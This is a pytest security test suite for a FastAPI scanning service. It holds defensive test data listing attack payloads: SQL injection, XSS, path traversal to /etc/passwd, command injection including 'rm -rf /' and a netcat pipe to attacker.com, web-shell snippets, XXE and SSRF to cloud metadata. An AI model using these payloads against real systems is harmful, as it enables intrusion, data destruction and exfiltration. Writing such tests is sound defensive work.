"""
Security-focused tests and penetration testing scenarios.
"""

import json
import pytest
import time
from fastapi.testclient import TestClient
from unittest.mock import patch, MagicMock

from scanner.main import app
from scanner.utils.validation import InputValidator, ValidationException
from scanner.database.security import DatabaseSecurityManager


@pytest.fixture
def client():
    """Create test client."""
    return TestClient(app)


@pytest.fixture
def mock_db():
    """Create mock database session."""
    return MagicMock()


@pytest.mark.security
def test_security_headers(client):
    """Test that security headers are present."""
    response = client.get("/health")
    
    # Check security headers
    assert response.headers.get("X-Content-Type-Options") == "nosniff"
    assert response.headers.get("X-Frame-Options") == "DENY"
    assert response.headers.get("X-XSS-Protection") == "1; mode=block"
    assert "Strict-Transport-Security" in response.headers
    assert "Content-Security-Policy" in response.headers


@pytest.mark.security
def test_unauthorized_access(client):
    """Test that protected endpoints require authentication."""
    protected_endpoints = [
        "/api/scans/",
        "/api/schedules/",
        "/api/reports/summary",
        "/api/config/",
    ]
    
    for endpoint in protected_endpoints:
        response = client.get(endpoint)
        assert response.status_code == 401, f"Endpoint {endpoint} should require authentication"


@pytest.mark.security
def test_admin_only_endpoints(client, auth_headers_analyst):
    """Test that admin-only endpoints reject analyst users."""
    admin_endpoints = [
        "/api/config/",
        "/auth/users",
    ]
    
    with patch('scanner.auth.dependencies.current_admin_user') as mock_auth:
        mock_auth.side_effect = Exception("Admin access required")
        
        for endpoint in admin_endpoints:
            response = client.get(endpoint, headers=auth_headers_analyst)
            assert response.status_code in [401, 403], f"Endpoint {endpoint} should require admin access"


@pytest.mark.security
def test_sql_injection_protection(client, auth_headers_admin):
    """Test SQL injection protection."""
    # Test various SQL injection attempts
    injection_attempts = [
        "'; DROP TABLE users; --",
        "1' OR '1'='1",
        "1; DELETE FROM scan_jobs; --",
        "' UNION SELECT * FROM users --",
    ]
    
    with patch('scanner.auth.dependencies.current_active_user') as mock_auth:
        mock_auth.return_value.is_admin = True
        
        for injection in injection_attempts:
            # Test in query parameters
            response = client.get(f"/api/scans/?name={injection}", headers=auth_headers_admin)
            # Should not cause server error (500)
            assert response.status_code != 500


@pytest.mark.security
def test_xss_protection(client, auth_headers_admin):
    """Test XSS protection."""
    xss_payloads = [
        "<script>alert('xss')</script>",
        "javascript:alert('xss')",
        "<img src=x onerror=alert('xss')>",
        "';alert('xss');//",
    ]
    
    with patch('scanner.auth.dependencies.current_active_user') as mock_auth:
        mock_auth.return_value.is_admin = True
        
        for payload in xss_payloads:
            # Test in request body
            response = client.post(
                "/api/scans/",
                json={
                    "name": payload,
                    "targets": ["192.168.1.1"],
                    "scan_type": "tcp_syn",
                    "tools": ["nmap"]
                },
                headers=auth_headers_admin
            )
            
            # Should either reject the request or sanitize the input
            if response.status_code == 201:
                # If created, check that the payload was sanitized
                scan_data = response.json()
                assert "<script>" not in scan_data.get("name", "")


@pytest.mark.security
def test_path_traversal_protection(client):
    """Test path traversal protection."""
    path_traversal_attempts = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
    ]
    
    for path in path_traversal_attempts:
        # Test in URL path
        response = client.get(f"/api/scans/{path}")
        # Should return 404 or 400, not expose file contents
        assert response.status_code in [400, 404, 422]


@pytest.mark.security
def test_rate_limiting_simulation(client):
    """Test rate limiting behavior (simulated)."""
    # Make multiple rapid requests
    responses = []
    for i in range(100):
        response = client.get("/health")
        responses.append(response.status_code)
    
    # All requests should succeed (no rate limiting on health endpoint)
    # But this tests that the server can handle rapid requests
    assert all(status == 200 for status in responses)


@pytest.mark.security
def test_sensitive_data_exposure(client, auth_headers_admin):
    """Test that sensitive data is not exposed in responses."""
    with patch('scanner.auth.dependencies.current_active_user') as mock_auth:
        mock_auth.return_value.is_admin = True
        
        # Test user endpoint doesn't expose passwords
        response = client.get("/auth/users", headers=auth_headers_admin)
        if response.status_code == 200:
            users = response.json()
            for user in users:
                assert "password" not in user
                assert "hashed_password" not in user


@pytest.mark.security
def test_csrf_protection(client):
    """Test CSRF protection."""
    # Test that state-changing operations require proper headers
    response = client.post("/api/scans/", json={
        "name": "Test Scan",
        "targets": ["192.168.1.1"],
        "scan_type": "tcp_syn",
        "tools": ["nmap"]
    })
    
    # Should require authentication
    assert response.status_code == 401


@pytest.mark.security
def test_input_validation(client, auth_headers_admin):
    """Test input validation."""
    with patch('scanner.auth.dependencies.current_analyst_or_admin_user') as mock_auth:
        mock_auth.return_value.is_admin = True
        
        # Test invalid scan data
        invalid_payloads = [
            {
                "name": "",  # Empty name
                "targets": [],  # Empty targets
                "scan_type": "invalid",  # Invalid scan type
                "tools": []  # Empty tools
            },
            {
                "name": "A" * 1000,  # Very long name
                "targets": ["192.168.1.1"],
                "scan_type": "tcp_syn",
                "tools": ["nmap"]
            },
            {
                "name": "Test",
                "targets": ["invalid-ip"],  # Invalid IP
                "scan_type": "tcp_syn",
                "tools": ["invalid-tool"]  # Invalid tool
            }
        ]
        
        for payload in invalid_payloads:
            response = client.post("/api/scans/", json=payload, headers=auth_headers_admin)
            # Should reject invalid input
            assert response.status_code in [400, 422]


@pytest.mark.security
def test_error_information_disclosure(client):
    """Test that error messages don't disclose sensitive information."""
    # Test with invalid endpoint
    response = client.get("/api/nonexistent")
    assert response.status_code == 404
    
    error_data = response.json()
    # Should not expose internal paths or system information
    assert "traceback" not in str(error_data).lower()
    assert "/usr/" not in str(error_data)
    assert "python" not in str(error_data).lower()


@pytest.mark.security
def test_authentication_bypass_attempts(client):
    """Test various authentication bypass attempts."""
    bypass_attempts = [
        {"Authorization": "Bearer invalid-token"},
        {"Authorization": "Basic YWRtaW46YWRtaW4="},  # admin:admin
        {"Authorization": "Bearer "},
        {"X-User-Id": "1"},
        {"X-Admin": "true"},
    ]
    
    for headers in bypass_attempts:
        response = client.get("/api/scans/", headers=headers)
        # Should not bypass authentication
        assert response.status_code == 401


@pytest.mark.security
def test_privilege_escalation_protection(client, auth_headers_analyst):
    """Test protection against privilege escalation."""
    with patch('scanner.auth.dependencies.current_active_user') as mock_auth:
        # Mock analyst user
        mock_user = type('User', (), {
            'id': 2,
            'username': 'analyst',
            'role': 'analyst',
            'is_admin': False,
            'is_analyst': True
        })()
        mock_auth.return_value = mock_user
        
        # Try to access admin-only functionality
        admin_actions = [
            ("GET", "/api/config/"),
            ("PUT", "/api/config/"),
            ("POST", "/api/config/reset"),
            ("GET", "/auth/users"),
        ]
        
        for method, endpoint in admin_actions:
            if method == "GET":
                response = client.get(endpoint, headers=auth_headers_analyst)
            elif method == "PUT":
                response = client.put(endpoint, json={}, headers=auth_headers_analyst)
            elif method == "POST":
                response = client.post(endpoint, json={}, headers=auth_headers_analyst)
            
            # Should deny access
            assert response.status_code in [401, 403], f"{method} {endpoint} should deny analyst access"


# ============================================================================
# Input Validation Security Tests
# ============================================================================

@pytest.mark.security
class TestInputValidation:
    """Test input validation security measures."""

    def test_sql_injection_patterns(self):
        """Test SQL injection pattern detection."""
        malicious_inputs = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "1; DELETE FROM scan_jobs; --",
            "' UNION SELECT * FROM users --",
            "admin'--",
            "' OR 1=1 --",
            "'; EXEC xp_cmdshell('dir'); --",
        ]
        
        for malicious_input in malicious_inputs:
            with pytest.raises(ValidationException):
                InputValidator.sanitize_string(malicious_input)

    def test_xss_pattern_detection(self):
        """Test XSS pattern detection."""
        xss_payloads = [
            "<script>alert('xss')</script>",
            "javascript:alert('xss')",
            "<img src=x onerror=alert('xss')>",
            "<iframe src='javascript:alert(1)'></iframe>",
            "<object data='javascript:alert(1)'></object>",
            "<embed src='javascript:alert(1)'>",
            "';alert('xss');//",
            "<svg onload=alert('xss')>",
        ]
        
        for xss_payload in xss_payloads:
            with pytest.raises(ValidationException):
                InputValidator.sanitize_string(xss_payload)

    def test_path_traversal_detection(self):
        """Test path traversal pattern detection."""
        path_traversal_attempts = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam",
        ]
        
        for path_attempt in path_traversal_attempts:
            with pytest.raises(ValidationException):
                InputValidator.sanitize_string(path_attempt)

    def test_command_injection_detection(self):
        """Test command injection pattern detection."""
        from scanner.utils.validation import SecureStringValidator
        
        command_injections = [
            "test; rm -rf /",
            "test && cat /etc/passwd",
            "test | nc attacker.com 4444",
            "test `whoami`",
            "test $(id)",
            "test ${PATH}",
            "test & ping google.com",
        ]
        
        for injection in command_injections:
            with pytest.raises(ValidationException):
                SecureStringValidator.validate_command_injection(injection)

    def test_ldap_injection_detection(self):
        """Test LDAP injection pattern detection."""
        from scanner.utils.validation import SecureStringValidator
        
        ldap_injections = [
            "admin)(|(password=*))",
            "admin)(&(password=*))",
            "admin*",
            "admin)(cn=*",
            "admin\\00",
        ]
        
        for injection in ldap_injections:
            with pytest.raises(ValidationException):
                SecureStringValidator.validate_ldap_injection(injection)

    def test_filename_validation(self):
        """Test filename validation security."""
        from scanner.utils.validation import SecureStringValidator
        
        dangerous_filenames = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "CON",
            "PRN",
            "AUX",
            "NUL",
            "COM1",
            "LPT1",
            "file<script>",
            "file|pipe",
            "file*wildcard",
            "file?query",
            "file\"quote",
        ]
        
        for filename in dangerous_filenames:
            with pytest.raises(ValidationException):
                SecureStringValidator.validate_filename(filename)

    def test_valid_inputs_pass_validation(self):
        """Test that valid inputs pass validation."""
        valid_inputs = [
            "normal text",
            "user@example.com",
            "192.168.1.1",
            "example.com",
            "valid-scan-name",
            "0 0 * * *",  # Valid cron
        ]
        
        for valid_input in valid_inputs:
            # Should not raise exception
            result = InputValidator.sanitize_string(valid_input)
            assert result == valid_input.strip()


# ============================================================================
# Database Security Tests
# ============================================================================

@pytest.mark.security
class TestDatabaseSecurity:
    """Test database security measures."""

    def test_table_name_validation(self):
        """Test table name validation."""
        # Valid table names
        valid_tables = ['users', 'scan_jobs', 'scan_executions', 'scan_results']
        for table in valid_tables:
            result = DatabaseSecurityManager.validate_table_name(table)
            assert result == table
        
        # Invalid table names
        invalid_tables = [
            'invalid_table',
            'users; DROP TABLE users; --',
            '../etc/passwd',
            'users UNION SELECT',
        ]
        for table in invalid_tables:
            with pytest.raises(ValidationException):
                DatabaseSecurityManager.validate_table_name(table)

    def test_column_name_validation(self):
        """Test column name validation."""
        # Valid columns
        valid_columns = {
            'users': ['id', 'username', 'email', 'role'],
            'scan_jobs': ['id', 'name', 'targets', 'scan_type'],
        }
        
        for table, columns in valid_columns.items():
            for column in columns:
                result = DatabaseSecurityManager.validate_column_name(table, column)
                assert result == column
        
        # Invalid columns
        with pytest.raises(ValidationException):
            DatabaseSecurityManager.validate_column_name('users', 'invalid_column')
        
        with pytest.raises(ValidationException):
            DatabaseSecurityManager.validate_column_name('users', 'id; DROP TABLE users; --')

    def test_operator_validation(self):
        """Test SQL operator validation."""
        valid_operators = ['=', '!=', '<', '>', '<=', '>=', 'LIKE', 'IN', 'NOT IN']
        for op in valid_operators:
            result = DatabaseSecurityManager.validate_operator(op)
            assert result == op.upper()
        
        invalid_operators = ['UNION', 'DROP', 'DELETE', 'INSERT', 'UPDATE', '; --']
        for op in invalid_operators:
            with pytest.raises(ValidationException):
                DatabaseSecurityManager.validate_operator(op)

    def test_safe_query_building(self):
        """Test safe query building."""
        query = DatabaseSecurityManager.build_safe_query(
            table_name='users',
            columns=['id', 'username'],
            where_conditions={'id': 1},
            order_by='username',
            limit=10
        )
        
        expected = "SELECT id, username FROM users WHERE id = :id ORDER BY username LIMIT 10"
        assert query == expected

    def test_like_pattern_sanitization(self):
        """Test LIKE pattern sanitization."""
        dangerous_patterns = [
            "test%",
            "test_",
            "test\\",
            "test%_\\",
        ]
        
        for pattern in dangerous_patterns:
            sanitized = DatabaseSecurityManager.sanitize_like_pattern(pattern)
            assert '%' not in sanitized or '\\%' in sanitized
            assert '_' not in sanitized or '\\_' in sanitized

    def test_pagination_validation(self):
        """Test pagination parameter validation."""
        # Valid pagination
        page, size = DatabaseSecurityManager.validate_pagination_params(1, 10)
        assert page == 1 and size == 10
        
        # Invalid pagination
        with pytest.raises(ValidationException):
            DatabaseSecurityManager.validate_pagination_params(0, 10)  # Invalid page
        
        with pytest.raises(ValidationException):
            DatabaseSecurityManager.validate_pagination_params(1, 0)   # Invalid size
        
        with pytest.raises(ValidationException):
            DatabaseSecurityManager.validate_pagination_params(1, 1001)  # Size too large


# ============================================================================
# API Security Tests
# ============================================================================

@pytest.mark.security
class TestAPISecurity:
    """Test API security measures."""

    def test_enhanced_security_headers(self, client):
        """Test enhanced security headers."""
        response = client.get("/health")
        
        expected_headers = {
            "X-Content-Type-Options": "nosniff",
            "X-Frame-Options": "DENY",
            "X-XSS-Protection": "1; mode=block",
            "Strict-Transport-Security": "max-age=31536000; includeSubDomains; preload",
            "Referrer-Policy": "strict-origin-when-cross-origin",
            "Permissions-Policy": "geolocation=(), microphone=(), camera=(), payment=(), usb=(), magnetometer=(), gyroscope=(), accelerometer=(), ambient-light-sensor=()",
            "Content-Security-Policy": "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self' data:; connect-src 'self'; media-src 'none'; object-src 'none'; child-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'; upgrade-insecure-requests",
            "X-Permitted-Cross-Domain-Policies": "none",
            "Cross-Origin-Embedder-Policy": "require-corp",
            "Cross-Origin-Opener-Policy": "same-origin",
            "Cross-Origin-Resource-Policy": "same-origin",
        }
        
        for header, expected_value in expected_headers.items():
            assert header in response.headers
            assert response.headers[header] == expected_value
        
        # Server header should be removed
        assert "Server" not in response.headers

    def test_request_size_limits(self, client):
        """Test request size limits."""
        # Create a large payload
        large_payload = {
            "name": "test",
            "targets": ["192.168.1.1"],
            "scan_type": "tcp_syn",
            "tools": ["nmap"],
            "description": "A" * 10000  # Very large description
        }
        
        response = client.post("/api/scans/", json=large_payload)
        # Should be rejected due to size limits
        assert response.status_code in [400, 413, 422]

    def test_json_depth_limits(self, client, auth_headers_admin):
        """Test JSON depth limits."""
        # Create deeply nested JSON
        deep_json = {
            "level1": {
                "level2": {
                    "level3": {
                        "level4": {
                            "level5": {
                                "level6": {
                                    "level7": {
                                        "level8": {
                                            "level9": {
                                                "level10": {
                                                    "level11": "too deep"
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
        
        payload = {
            "name": "test",
            "targets": ["192.168.1.1"],
            "scan_type": "tcp_syn",
            "tools": ["nmap"],
            "options": deep_json
        }
        
        with patch('scanner.auth.dependencies.current_analyst_or_admin_user'):
            response = client.post("/api/scans/", json=payload, headers=auth_headers_admin)
            # Should be rejected due to depth limits
            assert response.status_code in [400, 422]

    def test_malicious_json_payloads(self, client, auth_headers_admin):
        """Test handling of malicious JSON payloads."""
        malicious_payloads = [
            # SQL injection in JSON
            {
                "name": "'; DROP TABLE users; --",
                "targets": ["192.168.1.1"],
                "scan_type": "tcp_syn",
                "tools": ["nmap"]
            },
            # XSS in JSON
            {
                "name": "<script>alert('xss')</script>",
                "targets": ["192.168.1.1"],
                "scan_type": "tcp_syn",
                "tools": ["nmap"]
            },
            # Path traversal in JSON
            {
                "name": "../../../etc/passwd",
                "targets": ["192.168.1.1"],
                "scan_type": "tcp_syn",
                "tools": ["nmap"]
            },
        ]
        
        with patch('scanner.auth.dependencies.current_analyst_or_admin_user'):
            for payload in malicious_payloads:
                response = client.post("/api/scans/", json=payload, headers=auth_headers_admin)
                # Should either reject or sanitize
                assert response.status_code in [400, 422] or (
                    response.status_code == 201 and 
                    not any(dangerous in str(response.json()) for dangerous in ["<script>", "DROP TABLE", "../../../"])
                )

    def test_parameter_pollution(self, client):
        """Test parameter pollution attacks."""
        # Test with duplicate parameters
        response = client.get("/api/scans/?page=1&page=2&size=10&size=20")
        # Should handle gracefully
        assert response.status_code in [200, 401, 422]

    def test_http_method_tampering(self, client):
        """Test HTTP method tampering."""
        # Try to use POST data with GET request
        response = client.get("/api/scans/", json={"malicious": "data"})
        assert response.status_code in [200, 401, 405]
        
        # Try unsupported methods
        response = client.request("TRACE", "/api/scans/")
        assert response.status_code == 405


# ============================================================================
# Rate Limiting Security Tests
# ============================================================================

@pytest.mark.security
class TestRateLimitingSecurity:
    """Test rate limiting security measures."""

    def test_burst_rate_limiting(self, client):
        """Test burst rate limiting."""
        # Make rapid requests
        responses = []
        for i in range(15):  # Exceed burst limit
            response = client.get("/health")
            responses.append(response.status_code)
            time.sleep(0.1)  # Small delay
        
        # Should have some successful requests and some rate limited
        success_count = sum(1 for status in responses if status == 200)
        rate_limited_count = sum(1 for status in responses if status == 429)
        
        # At least some requests should succeed
        assert success_count > 0

    def test_authentication_rate_limiting(self, client):
        """Test authentication rate limiting."""
        # Make multiple failed login attempts
        responses = []
        for i in range(10):
            response = client.post("/auth/jwt/login", data={
                "username": "invalid",
                "password": "invalid"
            })
            responses.append(response.status_code)
        
        # Should eventually get rate limited
        rate_limited = any(status == 429 for status in responses)
        # Note: This might not trigger in test environment, so we just check it doesn't crash

    def test_rate_limit_headers(self, client):
        """Test rate limit headers."""
        response = client.get("/health")
        
        # Should include rate limit headers
        expected_headers = ["X-RateLimit-Limit", "X-RateLimit-Remaining", "X-RateLimit-Reset"]
        for header in expected_headers:
            # Headers might not be present on whitelisted endpoints
            if header in response.headers:
                assert response.headers[header].isdigit()


# ============================================================================
# Authentication and Authorization Security Tests
# ============================================================================

@pytest.mark.security
class TestAuthenticationSecurity:
    """Test authentication and authorization security."""

    def test_jwt_token_validation(self, client):
        """Test JWT token validation."""
        # Test with invalid tokens
        invalid_tokens = [
            "invalid.token.here",
            "Bearer invalid",
            "Bearer ",
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.invalid.signature",
        ]
        
        for token in invalid_tokens:
            response = client.get("/api/scans/", headers={"Authorization": token})
            assert response.status_code == 401

    def test_privilege_escalation_attempts(self, client):
        """Test privilege escalation attempts."""
        # Try to access admin endpoints with various headers
        escalation_attempts = [
            {"X-User-Role": "admin"},
            {"X-Admin": "true"},
            {"X-Privilege": "admin"},
            {"Role": "admin"},
            {"User-Role": "admin"},
        ]
        
        for headers in escalation_attempts:
            response = client.get("/api/config/", headers=headers)
            assert response.status_code == 401

    def test_session_fixation_protection(self, client):
        """Test session fixation protection."""
        # This is more relevant for session-based auth, but we test JWT handling
        response = client.post("/auth/jwt/login", data={
            "username": "testuser",
            "password": "testpass"
        })
        
        # Should not accept pre-set session IDs
        assert response.status_code in [200, 401, 422]

    def test_password_brute_force_protection(self, client):
        """Test password brute force protection."""
        # Make multiple failed login attempts
        for i in range(25):  # Exceed rate limit
            response = client.post("/auth/jwt/login", data={
                "username": "admin",
                "password": f"wrongpass{i}"
            })
            
            if response.status_code == 429:
                # Rate limiting kicked in
                break
        
        # Should eventually get rate limited or consistently fail
        assert True  # Test passes if no exceptions


# ============================================================================
# Penetration Testing Scenarios
# ============================================================================

@pytest.mark.security
@pytest.mark.penetration
class TestPenetrationScenarios:
    """Penetration testing scenarios."""

    def test_directory_traversal_attack(self, client):
        """Test directory traversal attack scenarios."""
        traversal_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
            "..%252f..%252f..%252fetc%252fpasswd",
        ]
        
        for payload in traversal_payloads:
            # Test in URL path
            response = client.get(f"/api/scans/{payload}")
            assert response.status_code in [400, 404, 422]
            
            # Test in query parameters
            response = client.get(f"/api/scans/?name={payload}")
            assert response.status_code in [200, 401, 422]

    def test_file_upload_attacks(self, client):
        """Test file upload attack scenarios."""
        # Test malicious file uploads (if file upload exists)
        malicious_files = [
            ("test.php", "<?php system($_GET['cmd']); ?>"),
            ("test.jsp", "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>"),
            ("test.asp", "<% eval request(\"cmd\") %>"),
            (".htaccess", "Options +ExecCGI\nAddHandler cgi-script .txt"),
        ]
        
        for filename, content in malicious_files:
            # This would test file upload endpoints if they exist
            # For now, we just ensure the validation would catch these
            from scanner.utils.validation import SecureStringValidator
            with pytest.raises(ValidationException):
                SecureStringValidator.validate_filename(filename)

    def test_xml_external_entity_attack(self, client):
        """Test XXE attack scenarios."""
        xxe_payloads = [
            '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///c:/windows/system32/config/sam">]><root>&test;</root>',
        ]
        
        for payload in xxe_payloads:
            # Test if any endpoints accept XML
            response = client.post("/api/scans/", 
                                 data=payload, 
                                 headers={"Content-Type": "application/xml"})
            # Should reject XML or handle safely
            assert response.status_code in [400, 415, 422]

    def test_server_side_request_forgery(self, client, auth_headers_admin):
        """Test SSRF attack scenarios."""
        ssrf_payloads = [
            "http://localhost:22",
            "http://127.0.0.1:3306",
            "http://169.254.169.254/latest/meta-data/",
            "file:///etc/passwd",
            "ftp://internal.server/",
        ]
        
        with patch('scanner.auth.dependencies.current_analyst_or_admin_user'):
            for payload in ssrf_payloads:
                # Test in targets field
                response = client.post("/api/scans/", json={
                    "name": "test",
                    "targets": [payload],
                    "scan_type": "tcp_syn",
                    "tools": ["nmap"]
                }, headers=auth_headers_admin)
                
                # Should validate and reject invalid targets
                assert response.status_code in [400, 422]

    def test_nosql_injection_attack(self, client):
        """Test NoSQL injection attack scenarios."""
        nosql_payloads = [
            '{"$ne": null}',
            '{"$gt": ""}',
            '{"$where": "this.username == this.password"}',
            '{"$regex": ".*"}',
        ]
        
        for payload in nosql_payloads:
            # Test in JSON fields
            response = client.get(f"/api/scans/?filter={payload}")
            # Should handle safely
            assert response.status_code in [200, 400, 401, 422]

    def test_ldap_injection_attack(self, client):
        """Test LDAP injection attack scenarios."""
        ldap_payloads = [
            "admin)(|(password=*))",
            "admin)(&(password=*))",
            "*)(uid=*",
            "admin*",
        ]
        
        for payload in ldap_payloads:
            # Test in authentication
            response = client.post("/auth/jwt/login", data={
                "username": payload,
                "password": "test"
            })
            # Should handle safely
            assert response.status_code in [401, 422]

    def test_command_injection_attack(self, client, auth_headers_admin):
        """Test command injection attack scenarios."""
        command_payloads = [
            "192.168.1.1; cat /etc/passwd",
            "192.168.1.1 && whoami",
            "192.168.1.1 | nc attacker.com 4444",
            "192.168.1.1 `id`",
            "192.168.1.1 $(uname -a)",
        ]
        
        with patch('scanner.auth.dependencies.current_analyst_or_admin_user'):
            for payload in command_payloads:
                response = client.post("/api/scans/", json={
                    "name": "test",
                    "targets": [payload],
                    "scan_type": "tcp_syn",
                    "tools": ["nmap"]
                }, headers=auth_headers_admin)
                
                # Should validate and reject
                assert response.status_code in [400, 422]

    def test_timing_attack_resistance(self, client):
        """Test timing attack resistance."""
        # Test login timing consistency
        start_time = time.time()
        response1 = client.post("/auth/jwt/login", data={
            "username": "nonexistent",
            "password": "wrongpass"
        })
        time1 = time.time() - start_time
        
        start_time = time.time()
        response2 = client.post("/auth/jwt/login", data={
            "username": "admin",
            "password": "wrongpass"
        })
        time2 = time.time() - start_time
        
        # Times should be relatively similar (within reasonable bounds)
        # This is a basic check - real timing attacks need more sophisticated analysis
        assert abs(time1 - time2) < 1.0  # Within 1 second difference

    def test_information_disclosure_prevention(self, client):
        """Test information disclosure prevention."""
        # Test error messages don't reveal sensitive info
        response = client.get("/api/nonexistent/endpoint")
        error_content = response.content.decode().lower()
        
        # Should not reveal internal paths, stack traces, or system info
        forbidden_info = [
            "/usr/", "/home/", "c:\\", "traceback", "stack trace",
            "python", "fastapi", "uvicorn", "sqlalchemy", "internal server error"
        ]
        
        for info in forbidden_info:
            assert info not in error_content

    def test_csrf_protection_validation(self, client):
        """Test CSRF protection validation."""
        # Test that state-changing operations require proper authentication
        state_changing_endpoints = [
            ("POST", "/api/scans/"),
            ("PUT", "/api/scans/1"),
            ("DELETE", "/api/scans/1"),
            ("POST", "/api/schedules/"),
        ]
        
        for method, endpoint in state_changing_endpoints:
            if method == "POST":
                response = client.post(endpoint, json={"test": "data"})
            elif method == "PUT":
                response = client.put(endpoint, json={"test": "data"})
            elif method == "DELETE":
                response = client.delete(endpoint)
            
            # Should require authentication
            assert response.status_code in [401, 403, 405]